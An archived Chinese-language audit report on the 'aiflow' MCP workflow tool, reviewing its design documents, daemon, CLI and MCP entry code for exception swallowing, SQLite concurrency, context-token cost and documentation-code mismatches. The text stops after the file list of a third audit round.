# aiflow 第三方独立审计报告

> **ARCHIVED（2026-11-19）**：本文已归档到 `docs/archive/`，是**历史审计记录**，不是当前开发路线。当前路线见 `docs/ROUTE.md`（W0-W6）；运行模型见 `ARCHITECTURE.md` §1.1；操作模型见 `docs/OPERATING_MODEL.md`。P0/P1/P2 是质量债，不要拿旧结论当新主线。

## 1. 基线预期与愿景对齐（文档审阅结论）
## 2. 核心调度与状态机审查（代码审阅）
## 3. 执行层与硬件交互审查（代码审阅）
## 4. 认知层与意图解析审查（代码审阅）
## 5. 工作流闭环与异常兜底审查（代码审阅）
## 6. 架构走歪与临时妥协痕迹总结（综合评估）1
# aiflow 审计记录




---

# Round 1｜审计批次：设计声明层（VISION / ARCHITECTURE / PROGRESS / README / CONVERSATION_RULES）

## 【文件列表】
- `docs/VISION.md`（L0 终局愿景）
- `ARCHITECTURE.md`（L1 架构 v4.1）
- `docs/PROGRESS.md`（L3 当前状态）
- `README.md`（L2 契约 v4.1）
- `CONVERSATION_RULES.md`（L4 开发硬规则）

> 本轮均为设计/契约文档，**未审阅业务代码**。以下结论为“文档级风险假设”，需后续代码审查逐一证实或推翻。

---

## 【视角分析】

### 一、工作流调度引擎健壮性（架构师视角）

**1. 集中式编排的“单点错误放大”被严重低估。**
`ARCHITECTURE.md` §3.3 引用 DeepMind 研究论证集中式编排“性价比最优”，选择本身有文献支撑。但同一研究的关键数字是 **集中式编排仍有 4.4× 错误放大**（相比独立多 Agent 的 17.2× 只是更好，而非安全）。这意味着编排层每一个节点的异常处理缺陷都会被 4.4 倍放大。而 `PROGRESS.md` §3.1 自认 `runner.py` 仍有 `except Exception: pass` 吞异常——在集中式架构下，这不是“小瑕疵”，而是**系统性放大器的输入源**。节点失败被静默吞掉 → 状态机进入不一致状态 → 后续节点基于错误前置条件执行 → 错误在链路末端才暴露，定位成本呈指数上升。

**2. SQLite 四表具备 checkpoint 的“形”，但缺 durable execution 的“神”。**
`tasks` 表有 `checkpoint_ver`、`retry_count`，`README.md` §5.2 定义了状态机枚举。但文档**从未说明节点级副作用的幂等性策略**：如果 `apply_patch` 执行后进程崩溃，`retry_count` 递增后重试，是否会重复 apply 同一 patch？如果 `deploy` 已把二进制推到目标板，verify 前崩溃，重试是否会二次部署？checkpoint 恢复的语义边界（“已完成步骤不重复执行”是否成立）在文档中是空白。LangGraph 生态已有明确教训：**checkpointer ≠ durable execution**，SQLite 存储状态不等于具备重放安全性。

**3. 资源锁的 heartbeat 缺位在 stdio 模型下是结构性问题。**
`README.md` §6 声明“不做跨机器通信（MCP 本地 stdio 足够）”。但 stdio 的部署模型是 **每个客户端会话独立子进程、独立状态**。而 `resource_locks` 存放在共享 SQLite 文件中，多个 aiflow 子进程（多 CC 窗口/多终端）会竞争同一张锁表。`PROGRESS.md` 承认“资源锁的 heartbeat 续租未接入”——在单进程下这只是“锁可能过期太早”，在多 stdio 子进程竞争下，则可能演变为**心跳竞争者之间的锁活锁或永久残留**。`cancel_task` 后的锁释放修复是好的，但只是症状级修补，未触及多进程竞争的根本。

**4. 工作流“验证失败回退”的循环收敛性未定义。**
链 1 和链 2 都写了“验证失败回 `propose_fix`（2 次）”。但**谁判定验证失败**没有说清。如果 `verify` 节点的判定依赖 LLM 对日志/输出的语义判断，那么 G7“确定性优先：编译看 exit code，测试看脚本”的承诺在 verify 节点上可能被架空。确定性验证的退出准则（exit code？脚本断言？人工 gate？）缺失，会导致回退循环的终止条件不可靠。

### 二、RAG 检索与无痕架构的融合（系统架构师 + 产品经理视角）

**5. “绝对无痕”与“全局 MCP 注册”的 context 经济学存在未明说的张力。**
无痕设计（不落 `.mcp.json`、不建 `.aiflow/`）确实做到了项目目录零污染，这是合理的差异化。但实现手段是 `aiflow setup` 写入 `~/.claude.json` 全局 `mcpServers`。外部社区对此有明确争议：**全局 MCP 配置会在所有会话中加载，消耗 context 预算**。aiflow 暴露 33 个工具，其 schema 本身就会占用可观 token。`ARCHITECTURE.md` §3 承诺“单次任务闭环控制在 20k–50k”，但全局工具常驻开销是任务开始前的固定扣除。**无痕的经济代价没有在 token 预算模型中被核算**。

**6. workspace 身份依赖路径 hash，记忆的“可携带性”未定义。**
`ARCHITECTURE.md` §1.1 规定记忆存放在 `data/workspaces/<project_name>_<hash>/`。如果用户重命名项目根目录、或在不同机器上 clone 到不同路径，`<hash>` 变化，历史 RAG 记忆（症状→证据→根因）将无法自动关联。对于一个以“记忆与复用”为核心价值主张的工具（`VISION.md` §1.1 明确将“记忆与复用”列为 aiflow 存在的三大理由之一），**记忆丢失于路径变更**是一个产品级可用性缺陷，而非小问题。

**7. RAG 症状历史库的“冷启动死亡螺旋”未讨论。**
`rag_search_symptom_history` 从历史成功案例中学习。但新公司、新项目的首次使用，历史库为空——语义解析只有 `classify_symptom` 的零样本能力可用。如果零样本分类在特定领域准确率不足，用户经历一次失败体验后可能不再使用，历史库永远无法积累。`VISION.md` 的 G1“换公司换项目只改 profile”与 G5/G6 的“动态信息闭环”在冷启动阶段缺乏兜底路径（如“主动询问用户确认症状标签”的轻量 gate）。这不是硬编码问题，是**产品接受度问题**。

### 三、Agent 自主决策能力（产品经理 + 系统架构师视角）

**8. “集中式编排”与“Agent 自主决策”的边界在文档中模糊。**
`VISION.md` §3.3 定位 aiflow 为“集中式编排的垂直 agent”，CC 是 orchestrator，工作流是确定性编排层。但工作流的“动态选链”（Fast Track vs Deep Track）是谁在做决策？如果是 CC（LLM）基于 `SymptomProfile` 决定调 `start_workflow(intent="debug_crash")`，那么**选链的决策权在 CC 侧，aiflow 只做被动机执行**。这意味着 aiflow 的“自主决策能力”主要体现在节点内部（如 `classify_symptom` 的 LLM 调用），而非编排层。文档反复强调“工作流是确定性编排层”，但**谁决定走哪条链、何时升级 Fast→Deep**，这个元决策的归属和失败模式没有展开。如果选链错误（Fast Track 处理了本该 Deep Track 的并发死锁），编排层没有自我纠正机制。

**9. 阶段 16 的“真机验证通过”缺乏可复现的验收准则。**
`PROGRESS.md` 记录了“用户输入‘板子出问题了，好像死机卡住了’→ LLM 提取 `['mcu_dead']` → JLink 抓取寄存器 → 诊断忙等待”的成功案例。这是一个真实的端到端演示，但它验证的是“在这一次输入上，LLM 恰好输出正确”。**没有定义分类准确率的评估集和通过阈值**。723+ 测试中是否包含语义分类的回归测试、覆盖多少种口语变体、是否包含负面样本（不该触发 `mcu_dead` 的输入）——文档未披露。对于“防硬编码”这一核心战役，验收标准不应是一次成功演示，而应是一个持续评估的语义分类基准。

### 四、MCU 硬件交互抽象层设计（嵌入式工程师视角）

**10. “设备标识”的差异泄漏到了用户配置层，adapter 抽象不完整。**
`PROGRESS.md` §2.3 记录：Keil 靠 Pack 驱动识别 `HC32L110C4UA` 全名，JLink 独立版不认后缀，解决方案是在 `profile.debug.jlink_device` 显式指定 `Cortex-M0`。这暴露了一个抽象层设计问题：**“调试探针能力差异”本应在 adapter 内部消化，却让用户手动降级填内核名**。如果换一颗芯片、换一个 JLink 版本，用户需要重新发现这个差异并手动配置。嵌入式 HAL 的经典最佳实践是“差异在抽象层内部被吸收，上层面对统一语义”。当前的 `jlink_device` 字段是“工具限制的透传”，而非“设备语义的抽象”。

**11. 多探针、多工具链的 adapter 契约尚未被压力测试。**
`ARCHITECTURE.md` 路线图阶段 14 明确 IAR/OpenOCD 未开始。当前 `debug_jlink` 的经验（`-NoGui 1`、`uvprojx` 解析、设备名降级）很可能带有 JLink 特异性。如果 adapter 接口没有在“至少两种探针实现”下验证过，契约的抽象边界大概率是不完整的——这是所有 HAL 设计的一般规律：**只有一个实现时，接口总是看起来“刚好够用”；第二个实现才会暴露泄漏**。阶段 14 推迟到后面做是合理的，但应把它视为“验证 adapter 契约”的架构关卡，而非单纯的功能补齐。

### 五、安全与边界（嵌入式 + 系统架构师交叉视角）

**12. `workspace_denied` 与 `write_paths` 的 enforcement 时序未明确。**
`README.md` §6.1 规定写文件/patch 越出 `write_paths` 永远 deny，policy 检查在工具函数入口。但 `review_diff` gate 发生在 `apply_patch` **之前**——如果用户在 gate 中手动编辑 patch 后提交（`edit` 选项），edited patch 是否重新经过 `write_paths` 校验？如果 `apply_patch` 的入口检查依赖的是“原始 patch 路径”而非“最终落盘路径”，存在绕过风险。文档没有定义 gate 后重新校验的时序。

---

## 【外部参考】

> 以下为联网搜索所得行业实践，**仅作比对参考，不直接照搬**。

**【外部参考 1｜MCP stdio 的部署模型局限】**
MCP stdio 传输将 server 作为客户端子进程启动，**每个用户/会话获得独立子进程和独立状态**，没有网络监听器，攻击面最小；但其结构性代价是状态隔离。相比之下，Streamable HTTP 按请求隔离错误，单个格式错误的输入通常不会导致进程退出。来源：Wati.io《MCP Transport: stdio vs Streamable HTTP》（2026-09）[reference:0]；Tencent Cloud 开发者社区对 stdio/本地 HTTP/远程托管的分界讨论[reference:1]。
**与本项目比对**：aiflow 选择 stdio 在“零网络面”和“单用户本地工具”场景下是合理的。但 `resource_locks` 是跨子进程共享 SQLite 文件，而 stdio 的“每会话独立子进程”意味着锁竞争是真实存在的。heartbeat 续租缺位在单进程假设下是边缘问题，在多 stdio 子进程下是结构性问题。**建议在后续代码审查中确认：aiflow 的 MCP server 是每个 CC 会话独立拉起，还是单例驻留？如果是前者，锁表需要进程级租约 + 过期回收的明确语义。**

**【外部参考 2｜全局 MCP 配置的 context 开销争议】**
社区实践存在分歧：有指南明确建议“不要在 `~/.claude.json` 全局 `mcpServers` 中配置 MCP，因为会在所有会话中加载并浪费 context 空间”，主张使用项目级 `.mcp.json`；也有来源将 User scope 标为“推荐”。来源：SkillUI《MCP 配置管理与最佳实践》[reference:2]；GitHub `ai-memory-mcp` 对 Claude Code 三种 scope 的整理。
**与本项目比对**：aiflow 的核心约束“项目目录零污染”排除了 `.mcp.json`。这不是错误选择，但**无痕的 context 代价必须被量化并纳入 token 预算模型**。33 个工具的 schema 常驻开销如果显著侵蚀“20k–50k 闭环预算”，则需要考虑工具分组暴露、或按需注入 schema 的机制（MCP 协议本身不支持动态工具列表，这可能是协议级限制，需在架构中明示）。

**【外部参考 3｜集中式编排的量化依据】**
Google Research / DeepMind / MIT 2025 研究的关键数字：独立多 Agent 错误放大 **17.2×**（最差），集中式编排 **4.4×**（成本效益最优），混合密集架构以 **515% 协调开销**换取约 **2% 的边际增益**。来源：Wazir 仓库对该研究的整理；OneReach 对集中式 MAS 模式的讨论[reference:5]。
**与本项目比对**：aiflow 的选择有数据支撑。但 4.4× 放大意味着**编排层的异常隔离质量是系统可靠性的乘数因子**。`except Exception: pass` 在集中式编排中不是风格问题，而是可靠性架构的否决项。建议将“节点异常必须结构化落盘 + 状态机进入显式失败态”列为后续代码审查的硬性检查点。

**【外部参考 4｜Checkpoint 不是 Durable Execution】**
SQLite 作为轻量 durable execution 后端在 Python 生态中已有实践（如 `python-durable`、`pyergon`、`Persistasaurus`），核心模式是“持久化执行日志 + 崩溃后从最后成功步骤恢复 + 已完成步骤不重复执行”。但 Diagrid 的分析明确指出：**LangGraph 等框架的 checkpointer 并不等同于生产级 durable execution**，checkpoint 保存的是图状态，而非副作用的事务性边界。来源：morling.dev《Building a Durable Execution Engine With SQLite》（2025-11）[reference:6]；PyPI `pyergon` 对“resumes from last successful step / completed steps never re-execute”的声明[reference:7]；Diagrid《Why Checkpoints Aren’t Durable Execution》（2026-02）[reference:8]。
**与本项目比对**：aiflow 的 `tasks.checkpoint_ver` 是状态检查点的雏形，但文档未定义“apply_patch / deploy 等有副作用节点的幂等键与重放抑制”。**建议在代码审查中重点检查：节点执行前是否有 execution log / idempotency key；重试时是否有机制跳过已成功副作用。**

**【外部参考 5｜嵌入式 HAL 的差异吸收原则】**
嵌入式系统社区的一般共识：低层硬件相关代码应与软件解耦，HAL 应“在抽象层内部吸收平台差异”，使上层面对统一语义。来源：StackOverflow 嵌入式 HAL 讨论；`embedded-hal` trait 设计对“platform-dependencies”的抽象理念[reference:10]。
**与本项目比对**：`jlink_device` 手动填 `Cortex-M0` 是差异泄漏的典型症状。建议后续审查 adapter 契约时，检查是否可以把“设备名 → 探针支持的内核”的解析逻辑放在 JLink adapter 内部，profile 只声明芯片型号或 uvprojx 路径，由 adapter 负责适配具体探针的能力边界。这也直接关系到阶段 14 引入 OpenOCD/IAR 时契约是否可复用。

---

## 【本轮初步结论与后续验证清单】

| # | 风险假设 | 严重度 | 需在后续代码审查中验证 |
|---|---|---|---|
| R1-1 | `except Exception: pass` 在集中式编排下放大为系统性风险 | 高 | `runner.py` 吞异常的实际位置与影响面；节点失败是否强制进入 `failed` 状态 |
| R1-2 | 节点副作用无幂等/重放抑制，checkpoint 形似而神不似 | 高 | `apply_patch`/`deploy` 是否有 execution log 或 idempotency key |
| R1-3 | heartbeat 缺位 + stdio 多子进程 = 锁活锁/残留 | 高 | MCP server 进程模型；锁表是否有过期回收的原子操作 |
| R1-4 | 全局 MCP 注册的 context 开销未纳入 token 预算 | 中 | 33 工具 schema 的实际 token 占用；是否有分组/按需暴露机制 |
| R1-5 | workspace hash 依赖路径，记忆不可携带 | 中 | 是否有稳定的项目身份锚（如 git remote URL） |
| R1-6 | 语义分类验收依赖单次演示，无评估基准 | 中 | 测试集是否包含口语变体、负面样本、跨领域样本 |
| R1-7 | `jlink_device` 差异泄漏，adapter 抽象不完整 | 中 | adapter 契约是否在第二种探针下验证过（阶段 14 的前置风险） |
| R1-8 | gate 后 `edit` 提交的 patch 是否重新校验 `write_paths` | 中 | `apply_patch` 入口的最终落盘路径校验逻辑 |
| R1-9 | “验证失败”的判定是否真正确定性 | 中 | `verify` 节点的退出准则代码实现 |

> **下轮起，请指挥官在提供代码时优先覆盖**：`runner.py`（调度与异常处理）、锁管理模块、`apply_patch`/`deploy` 相关工具、`classify_symptom` 节点及其测试、MCP server 启动入口。


---

# Round 2｜审计批次：入口层与调度壳（CLAUDE.md / pyproject / cli.py / mcp_server.py / daemon.py）

## 【文件列表】
- `CLAUDE.md`（CC 行为约束，L4 配套）
- `pyproject.toml`（依赖与打包）
- `aiflow/cli.py`（CLI 入口，~700 行）
- `aiflow/mcp_server.py`（MCP 入口，~400 行）
- `aiflow/daemon.py`（后台调度壳，~200 行）

> 本轮仍未接触 `runner.py`、`state.py`、锁管理、`apply_patch`、`classify_symptom` 等核心业务模块。以下结论聚焦于“入口壳层”的架构质量。

---

## 【认知更新】

### 更新 R1-1：`except Exception: pass` 的位置比预想更关键——在 daemon 的调度心跳里

`PROGRESS.md` 将吞异常描述为“`runner.py` 里仍有个别”，但本轮在 `daemon.py` 中发现了**另一处结构性的吞异常**：

```python
def daemon_loop(...):
    ...
    while not stop_event.is_set():
        try:
            poll_once(db_path)
        except Exception:
            pass          # ← daemon.py, daemon_loop
        stop_event.wait(interval)
```

`daemon.py` 的 `recover_on_startup` 中还有一处：

```python
try:
    runner.run_workflow_sync(db_path, o["task_id"], o["workflow_name"])
    resumed += 1
except Exception:
    state.update_task(db_path, o["task_id"], status="failed", finished=True)
    failed += 1
```

第二处至少更新了状态（虽然丢失了异常信息），但 **`daemon_loop` 中的 `except Exception: pass` 是更危险的**：`poll_once` 内部如果 `state.claim_task` 或 `runner.run_workflow_sync` 抛出任何异常（包括 SQLite 锁超时、数据库损坏、profile 解析失败），daemon 会静默跳过本轮，**不记录任何痕迹**，下一个 `interval` 继续重试。如果异常是**确定性的**（如同一份坏 profile 导致每次 claim 后 run 必崩），daemon 会陷入“claim → 崩溃 → 静默 → 下一轮重新 claim”的**无限静默重试循环**，而指挥官的 `aiflow daemon status` 只会显示“running”，没有任何异常信号。这比 `runner.py` 里的吞异常更隐蔽，因为 daemon 是无人值守的后台进程，没有人会盯着它的输出。

### 更新 R1-2：daemon 的 `poll_once` 是**串行阻塞**的，单任务卡死会阻塞整个队列

```python
def poll_once(db_path):
    tasks = state.list_tasks(db_path, status="created", limit=100)
    for t in tasks.data["tasks"]:
        claim = state.claim_task(...)
        if not claim.ok or not claim.data.get("claimed"):
            continue
        runner.run_workflow_sync(db_path, t["task_id"], t["workflow_name"])  # ← 阻塞
        handled += 1
```

`run_workflow_sync` 是同步阻塞调用。如果第一个被 claim 的任务进入一个**长时间运行的节点**（如 `deploy` 等待 SSH 超时 600 秒、或 `debug_jlink` 卡在 `-NoGui` 的启动等待），后续所有 `created` 任务都无法被处理。`daemon` 没有并发度控制、没有任务级超时隔离、没有“正在执行的任务不阻塞新任务”的机制。在单用户本地工具的场景下，这或许可以接受，但 `README.md` 声明了“双入口，一套代码”——如果 CLI 的 `aiflow start` 和 daemon 同时存在，daemon 的串行性会导致 CLI 启动的任务在 daemon 模式下排队。

### 更新 R1-3：SQLite 连接**未见 WAL 模式与 busy_timeout**，多进程并发下锁冲突风险从“假设”变为“代码可见的缺失”

`cli.py` 和 `mcp_server.py` 中多处直接使用 `sqlite3.connect(db)`，`daemon.py` 的 `_pidfile_path` / `state` 调用也依赖同一 DB 文件。在本轮提供的代码范围内，**没有看到任何 `PRAGMA journal_mode=WAL` 或 `PRAGMA busy_timeout` 的设置**（可能在未提供的 `state.init_db` 中，但入口层没有显式保证）。如果 `state.init_db` 也没有设置，那么默认的 rollback journal 模式下，**多进程（MCP stdio 子进程 + daemon + CLI）同时写 `tasks` 表时，`database is locked` 会立即抛出**，而不是等待。`daemon_loop` 的 `except: pass` 会静默吞掉这个 `locked` 异常——两者叠加，形成“锁冲突 → daemon 静默跳过 → 任务永远停在 created”的完整故障链。

### 更新 R1-4（第一轮“全局 MCP context 开销”）从“未量化”变为“可量化”

33 个工具，每个 MCP tool schema 业界实测约 100–270 tokens[reference:0]。aiflow 的 33 个工具 schema **常驻开销约 3,300–8,900 tokens**，在每个 CC 会话开始时无条件注入。`ARCHITECTURE.md` 承诺的“单次任务闭环 20k–50k”中，这部分是**任务尚未开始前的固定扣除**。对于 Fast Track 的简单编译报错场景（目标本应是 20k 以下），schema 开销占比可能达到 **15–40%**，直接侵蚀 token 预算的核心卖点。

### 更新 R1-8：`start_workflow` 的 MCP 签名与 `CLAUDE.md` 的指令**不匹配**——这是一个可导致调用失败的协议级缺陷

`mcp_server.py` 中 `start_workflow` 的签名是：

```python
def start_workflow(name: str, project: str = "default",
                   params: dict[str, Any] | None = None,
                   db: str = ".aiflow/aiflow.db",
                   intent: str = "debug_crash") -> dict:
```

而 `CLAUDE.md` §2.1 强制要求 CC 调用：

```
start_workflow(workflow_name="auto", intent="debug_crash",
               symptom="<用户原话>", profile="<绝对路径>")
```

**`symptom` 和 `profile` 都不在 `start_workflow` 的签名中。** `profile` 只能通过 `params` dict 传递，`symptom` 同样只能通过 `params` 传递。如果 CC 严格按照 `CLAUDE.md` 的字面指令调用，MCP 层会收到未知参数 `symptom` 和 `profile`，触发 `invalid_arguments` 错误（MCP 网关的标准行为是对未知键或缺失必需键返回该错误）[reference:1]。更隐蔽的问题是：`name` 参数是必需的，但 `CLAUDE.md` 写的是 `workflow_name="auto"`——**参数名不匹配**。这意味着这份“CC 行为约束文档”如果被 CC 逐字执行，`start_workflow` 的调用会直接失败。这是一个**文档与代码契约脱节**的典型信号，而且发生在最核心的入口工具上。

### 更新 R1-5（补充）：`--db` 默认值 `.aiflow/aiflow.db` 与无痕架构存在直接矛盾

`cli.py` 中几乎所有子命令的 `--db` 默认值都是 `".aiflow/aiflow.db"`（`start`、`status`、`cancel`、`submit`、`list`、`show`、`task-logs`、`stats`、`clean`、`daemon` 全系列）。`mcp_server.py` 的 `start_workflow`、`get_task`、`submit_gate`、`cancel_task`、`list_tasks`、`list_artifacts`、`task_stats`、`task_summary`、`record_physical_measurement` 的 `db` 默认值也都是 `".aiflow/aiflow.db"`。

而 `ARCHITECTURE.md` 和 `README.md` 反复声明“**绝不在用户项目目录中产生 `.aiflow/`**”。如果 CC 在任何项目目录下调用 `start_workflow` 而不显式传 `db`，`_ensure_db` 会在 CWD 下创建 `.aiflow/aiflow.db`——**无痕承诺在这一刻被打破**。这不是理论风险，而是**默认参数路径上的直接违背**。文档中“无痕”的描述与代码中默认值的实现，至少有一方是错的。

---

## 【最新结论】

### 结论 A：`daemon_loop` 的吞异常 + SQLite 未显式启用 WAL/busy_timeout，构成“静默调度死亡”的完整链路

风险链条：
1. 多进程（MCP 子进程 + daemon + CLI）并发写 SQLite；
2. 未设置 `busy_timeout`，锁冲突时立即抛 `database is locked`；
3. `daemon_loop` 的 `except Exception: pass` 静默吞掉；
4. daemon 不记录、不告警、不降级，下一个 interval 重新尝试；
5. 如果冲突是持续性的（如长事务或 WAL 未启用导致写锁长时间持有），任务永远停在 `created`；
6. 指挥官只能看到 `daemon status: running`，看不到任何异常。

**严重度：高。** 这直接否定了 G7“确定性优先”在后台调度场景的承诺——后台调度变成了不确定性的黑盒。

### 结论 B：`CLAUDE.md` 是“写给 CC 的协议”，但该协议未被 MCP 签名约束验证

`CLAUDE.md` §2.1 的 `start_workflow(workflow_name="auto", ...)` 与 `mcp_server.py` 的 `start_workflow(name: str, ...)` 在参数名上不一致；`symptom` 和 `profile` 只能通过 `params` dict 传递，而 `CLAUDE.md` 将其写成顶层参数。这意味着 **CC 按文档执行会触发 `invalid_arguments`**。如果实际运行中 CC “聪明地”把 `symptom` 塞进 `params` 从而绕过了这个问题，那只能说明 CC 在“猜”，而 aiflow 的“确定性契约”在这一刻失效了。`CONVERSATION_RULES.md` R19“代码即真相”在这里被违反——文档（`CLAUDE.md`）与代码（`mcp_server.py`）冲突，且文档方向是错误的。

### 结论 C：33 工具暴露在单个 MCP server 下，schema 常驻开销未纳入 token 经济学

业界建议将 MCP 工具按 namespace 分组，每组控制在 10 个左右以获得最佳 token 效率；扁平 33 工具的 catalog 在简单任务上会产生显著的固定开销。aiflow 当前将“底层原语”（`ping`、`ssh_run`、`scp_put`、`build`、`deploy`）、“工作流入口”（`start_workflow`、`submit_gate`、`cancel_task`）、“认知工具”（`rag_search_code`、`retrieve_context`、`analyze_project`）、“观测工具”（`list_tasks`、`task_stats`）、“硬件调试”（`gdb_attach`、`debug_jlink`）全部平铺暴露。在 CC 的视角里，**没有“当前该用哪一组”的层级信号**，它必须从 33 个描述中自行判断。这与 `VISION.md` “不一股脑丢给 DS”的 token 节省理念存在张力——**工具发现阶段的 token 节省没有被设计**。

### 结论 D：`_cmd_clean` 的 `--purge` 逻辑本身暴露了无痕架构的“历史遗留”

`cli.py` 中 `_cmd_clean(purge=True)` 会删除 `proj_root / "CLAUDE.md"` 和 `proj_root / ".mcp.json"`。但 `ARCHITECTURE.md` v5.0 明确说“**绝对不产生任何多余文件（无 `.mcp.json`，无 `CLAUDE.md`）**”。`purge` 还在删除这些文件，说明**代码库中仍然保留着旧版（有痕版）的清理逻辑**，没有随无痕架构的声明同步退役。这不是功能缺陷，而是**架构声明与代码残留之间的不一致信号**——如果新用户从未生成过这些文件，`purge` 的这部分代码是死代码；如果旧用户升级上来，`purge` 是必要的向后兼容。但文档没有说明这一点，读者会困惑“为什么无痕工具要清理它声称从不生成的文件”。

### 结论 E：`start_workflow` 的 `name` 参数在 MCP 层没有约束为 `"auto"`，但 `CLAUDE.md` 只教了 `"auto"`

`mcp_server.py` 的 `start_workflow` 接受任意 `name` 字符串，`runner.start_workflow` 内部据此选链。`CLAUDE.md` 只告诉 CC 传 `workflow_name="auto"`。如果 CC 出于某种原因传了一个不存在的 workflow 名，`start_workflow` 的返回值会是失败，但**失败信息是否包含“可用的 workflow 列表”**没有在 MCP 层保证。CC 如果拿到一个模糊的失败，可能会反复猜测，消耗 turn。这不是 bug，而是**工具错误信息的可恢复性**问题——在集中式编排中，每个失败点的错误信息质量都会被 4.4× 放大。

---

## 【外部参考】

**【外部参考 6｜MCP 渐进式工具发现（Progressive Discovery）】**
MCP 官方客户端最佳实践明确建议：当工具定义占用 context 窗口的显著比例时，应切换到 **progressive discovery**——不把所有工具 schema 一次性注入，而是提供一个轻量 `search_tools` 元工具，按需加载完整定义。官方给出的阈值建议是“当工具定义占 context 窗口的 1%–5% 时触发切换”[reference:3]。同时，OpenAI 建议按 namespace 分组，每组少于 10 个函数以优化 token 效率和模型性能；行业实测将 45+ 扁平工具折叠为 10 个分组工具可减少 43–60% 的 token 消耗[reference:5]。
**与本项目比对**：aiflow 当前 33 工具平铺，处于“不切换 progressive discovery 就会持续付费”的区间。但 aiflow 的部署形态是 **MCP server 暴露给 CC**，而 progressive discovery 的 `search_tools` 机制属于**客户端（CC）侧**的能力，aiflow 作为 server 不能单方面强制 CC 使用渐进发现。可行的中间方案是：**在 aiflow 侧做 namespace 分组**（如 `aiflow_workflow`、`aiflow_debug`、`aiflow_rag`、`aiflow_observe` 四个子 server，或利用 MCP 的 namespace 机制），让 CC 至少能在“组”的粒度上做粗筛，而不是面对 33 个平铺工具。`AIFLOW_MCP_NAMESPACE` 环境变量已经存在于 `mcp_server.py` 中，说明命名空间机制有基础，但尚未用于工具分组。

**【外部参考 7｜SQLite WAL + busy_timeout 是多进程并发的最低配置】**
WAL 模式下读写可并发，但**同一时间仍只有一个写入者**；`busy_timeout` 是连接级设置，**每个新连接都必须单独设置**，只切换 WAL 不设置 timeout 不能解决所有锁冲突[reference:6][reference:7]。Python 的 `sqlite3.connect()` 虽然默认有 5 秒 timeout，但显式设置 `PRAGMA busy_timeout` 仍然是生产环境的标准做法，尤其是在多进程（daemon + MCP 子进程 + CLI）同时写同一 DB 文件的场景下。业界共识是：**长事务应尽快提交，网络/IO 操作放在事务外**，否则 `busy_timeout` 只能缓解短暂竞争，无法解决长事务导致的持续锁[reference:9]。
**与本项目比对**：aiflow 的 `tasks`、`resource_locks` 表是多进程共享的写热点。如果 `state.init_db` 未设置 WAL 和 `busy_timeout`，那么本轮发现的“daemon 静默吞 locked 异常”不是边缘情况，而是**默认配置下就会发生的正常失败路径**。建议在后续审查 `state.init_db` 时，将“每个连接是否执行 `PRAGMA journal_mode=WAL; PRAGMA busy_timeout=5000;`”列为硬性检查点。

**【外部参考 8｜MCP 工具签名不匹配的标准错误行为】**
MCP 网关在工具参数与声明 schema 不匹配时的标准行为是返回 `invalid_arguments`，错误详情中携带工具的完整期望签名，使调用方能在第一次错误中修正，而不是盲猜第二次[reference:10]。这意味着，如果 CC 按 `CLAUDE.md` 传入 `symptom` 和 `profile` 顶层参数，aiflow 的 MCP 层**不会自动将它们路由到 `params` 中**——它会直接拒绝或忽略，调用失败。
**与本项目比对**：这进一步确认了结论 B 的严重性。`CLAUDE.md` 的 `start_workflow` 调用示例需要与 `mcp_server.py` 的签名**逐字对齐**，或者 `mcp_server.py` 需要显式接受 `symptom` 和 `profile` 作为顶层可选参数并内部注入 `params`。当前两者处于“各说各话”的状态。

**【外部参考 9｜daemon 串行调度的隔离原则】**
在“单写入者 SQLite + 多任务队列”的架构中，业界的一般教训是：**不要让一个长任务阻塞队列的消费**。可行模式包括：每个任务在独立线程/进程中执行，主循环只负责 claim 和派发；或至少在 `run_workflow_sync` 外层加任务级超时，防止单个任务永久占用调度循环[reference:11]。SQLite 的 WAL 模式允许一个写入者 + 多个读取者，但**写入者仍然是串行的**——这更加要求调度器不要把“执行任务”和“消费队列”耦合在同一个循环迭代里。
**与本项目比对**：`daemon.py` 的 `poll_once` 将 claim 和执行放在同一个 `for` 循环内同步执行，`daemon_loop` 的 `while` 循环的每一次 `poll_once` 都可能被第一个任务的 `run_workflow_sync` 阻塞整个 `interval` 甚至更久。这不是“效率问题”，而是**后台调度在长任务场景下的可用性缺陷**。

---

## 【本轮验证清单更新】

| 原编号 | 状态 | 本轮证据 |
|---|---|---|
| R1-1（吞异常放大） | **证实 + 升级** | `daemon_loop` 中 `except Exception: pass` 是结构性位置；`recover_on_startup` 中吞异常但至少更新状态 |
| R1-2（副作用幂等） | 未触及 | 需 `runner.py` / `apply_patch` / `deploy` 代码 |
| R1-3（heartbeat + 多 stdio 进程） | **部分证实** | daemon 是独立进程写 SQLite；MCP stdio 是多子进程；WAL/busy_timeout 在入口层未见显式设置 |
| R1-4（全局 MCP context 开销） | **量化证实** | 33 工具 × 100–270 tokens ≈ 3.3k–8.9k tokens 常驻；分组建议 <10/namespace |
| R1-5（workspace hash 可携带性） | 未触及 | 需 `state` / `profile` 代码 |
| R1-6（语义分类评估基准） | 未触及 | 需 `classify_symptom` 及其测试 |
| R1-7（jlink_device 差异泄漏） | 未触及 | 需 adapter 代码 |
| R1-8（gate 后 write_paths 重校验） | 未触及 | 需 `apply_patch` 代码 |
| R1-9（verify 确定性） | 未触及 | 需 workflow 节点代码 |
| **新增 R2-1** | **`start_workflow` 签名与 `CLAUDE.md` 指令不匹配** | `mcp_server.py` 签名 vs `CLAUDE.md` §2.1 |
| **新增 R2-2** | **`--db` 默认值 `.aiflow/` 违背无痕承诺** | `cli.py` 全系列 + `mcp_server.py` 全系列默认值 |
| **新增 R2-3** | **daemon `poll_once` 串行阻塞，无任务级隔离** | `daemon.py` `poll_once` 同步 `run_workflow_sync` |
| **新增 R2-4** | **SQLite 未显式启用 WAL/busy_timeout** | 入口层连接创建处未见 PRAGMA（待 `state.init_db` 确认） |
| **新增 R2-5** | **`_cmd_clean --purge` 删除 `CLAUDE.md`/`.mcp.json` 与无痕声明矛盾** | `cli.py` `_cmd_clean` |

> **下轮优先请求**：`aiflow/core/state.py`（DB 连接与 PRAGMA 设置、`claim_task` 原子性）、`aiflow/core/runner.py`（工作流执行主循环、异常处理、`recover_running_tasks`）、锁管理模块、`aiflow/core/profile.py`（workspace hash 生成逻辑）。


---

# Round 3｜审计批次：调度引擎与状态层（runner / workflow_engine / state / result / summary / skill）

## 【文件列表】
- `aiflow/core/runner.py`（工作流执行主循环、锁、retry、gate、cancel）
- `aiflow/core/workflow_engine.py`（YAML 加载、节点注册、动态选链）
- `aiflow/core/state.py`（SQLite 持久化、锁、claim_task）
- `aiflow/core/result.py`（统一返回结构）
